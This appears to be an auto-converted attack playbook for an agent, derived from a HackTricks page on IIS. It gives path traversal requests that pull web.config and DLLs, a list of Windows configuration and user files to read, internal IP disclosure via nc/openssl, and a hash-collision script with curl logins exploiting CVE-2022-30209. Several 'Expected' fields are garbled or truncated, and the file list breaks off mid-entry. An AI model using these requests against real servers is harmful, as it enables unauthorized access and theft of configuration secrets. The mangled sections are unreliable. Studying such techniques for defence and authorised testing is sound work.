---
id: challenge-iis-internet-information-services-65e921
name: IIS - Internet Information Services
description: WhiteIntel is a dark-web fueled search engine that offers free functionalities to check if a company or its customers have been compromised by stealer malwares. Their primary goal of WhiteIntel is to combat account takeovers and ransomware attacks resulting from information-stealing malware. You can check their website and try their engine for free at: {% embed url="https://whiteintel.io" %} Test executable file extensions: asp aspx config php
category: web
triggers: [iis - internet information services, path_traversal, unknown, iis, internet, information, services]
tools: [curl, netcat, python, file, openssl]
artifacts: [.json, .conf, .log, .ini]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-19965efaf8d6
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# IIS - Internet Information Services

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-19965efaf8d6.json` (`TECH-BE8DA8328EB34F76`)
**Source validation:** `imported`

## When to use

- IIS - Internet Information Services
- path_traversal
- Unknown

## Steps

### 1. Internal IP Address disclosure

On any IIS server where you get a 302 you can try stripping the Host header and using HTTP/1.0 and inside the response the Location header could point you to the internal IP address: Response disclosing the internal IP:

```bash
nc -v domain.com 80
openssl s_client -connect domain.com:443
```

**Expected:** GET / HTTP/1.0 HTTP/1.1 302 Moved Temporarily Cache-Control: no-cache Pragma: no-cache Location: https://{target_ip}/owa/ Server: Microsoft-IIS/10.0 X-FEServer: NHEXCHANGE2016

### 2. **Exploring Binary Files**

An example of accessing the web.config file is shown below: This request reveals various settings and dependencies, such as: EntityFramework version AppSettings for webpages, client validation, and JavaScript System.web configurations for authentication and runtime System.webServer modules settings Runtime assembly bindings for numerous libraries like Microsoft.Owin, Newtonsoft.Json, and System.Web.Mvc These settings indicate that certain files, such as /bin/WebGrease.dll, are located within the Documented artifact: GET /download_page?id=..%2f..%2fweb.config HTTP/1.1 Host: example-mvc-application.minded

**Expected:** shown below: This request reveals various settings and dependencies, such as: EntityFramework version AppSettings for webpages, client validation, and JavaScript System.

### 3. **Namespaces and Web.Config**

MVC applications also define additional web.config files for specific namespaces to avoid repetitive declarations in each file, as demonstrated with a request to download another web.config: Documented artifact: GET /download_page?id=..%2f..%2fViews/web.config HTTP/1.1 Host: example-mvc-application.minded

### 4. **Downloading DLLs**

The mention of a custom namespace hints at a DLL named "WebApplication1" present in the /bin directory. Following this, a request to download the WebApplication1.dll is shown: This suggests the presence of other essential DLLs, like System.Web.Mvc.dll and System.Web.Optimization.dll, in the /bin directory. In a scenario where a DLL imports a namespace called WebApplication1.Areas.Minded, an attacker might infer the existence of other web.config files in predictable paths, such as /area-name/View Documented artifact: GET /download_page?id=..%2f..%2fbin/WebApplication1.dll HTTP/1.1 Host: example-mvc-application.minded

**Expected:** shown: This suggests the presence of other essential DLLs, like System.

### 5. Common files

From here Documented artifact: C:\Apache\conf\httpd.conf C:\Apache\logs\access.log C:\Apache\logs\error.log C:\Apache2\conf\httpd.conf C:\Apache2\logs\access.log C:\Apache2\logs\error.log C:\Apache22\conf\httpd.conf C:\Apache22\logs\access.log C:\Apache22\logs\error.log C:\Apache24\conf\httpd.conf C:\Apache24\logs\access.log C:\Apache24\logs\error.log C:\Documents and Settings\Administrator\NTUser.dat C:\php\php.ini C:\php4\php.ini C:\php5\php.ini C:\php7\php.ini C:\Program Files (x86)\Apache Group\Apache\conf\httpd.conf C:\Program Files (x86)\Apache Group\Apache\logs\access.log C:\Program Files (x86)\Apache Group\Apache\logs\error.log C:\Program Files (x86)\Apache Group\Apache2\conf\httpd.conf C:\Program Files (x86)\Apache Group\Apache2\logs\access.log C:\Program Files (x86)\Apache Group\Apache2\logs\error.log c:\Program Files (x86)\php\php.ini" C:\Program Files\Apache Group\Apache\conf\httpd.conf C:\Program Files\Apache Group\Apache\conf\logs\access.log C:\Program Files\Apache Group\

### 6. IIS Authentication Bypass with cached passwords (CVE-2022-30209)

Full report here: A bug in the code didn't properly check for the password given by the user, so an attacker whose password hash hits a key that is already in the cache will be able to login as that user .

**Expected:** # script for sanity check > type test.py def HashString(password): j = 0 for c in map(ord, password): j = c + (101*j)&0xffffffff return j assert HashString('test-for-CVE-2022-30209-auth-bypass') == HashString('ZeeiJT') # before the successful login > curl -I -su 'orange:ZeeiJT' 'http:///protected/' | findstr HTTP HTTP/1.1 401 Unauthorized # after the successful login > curl -I -su 'orange:ZeeiJT' 'http:///protected/' | findstr HTTP HTTP/1.1 200 OK

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
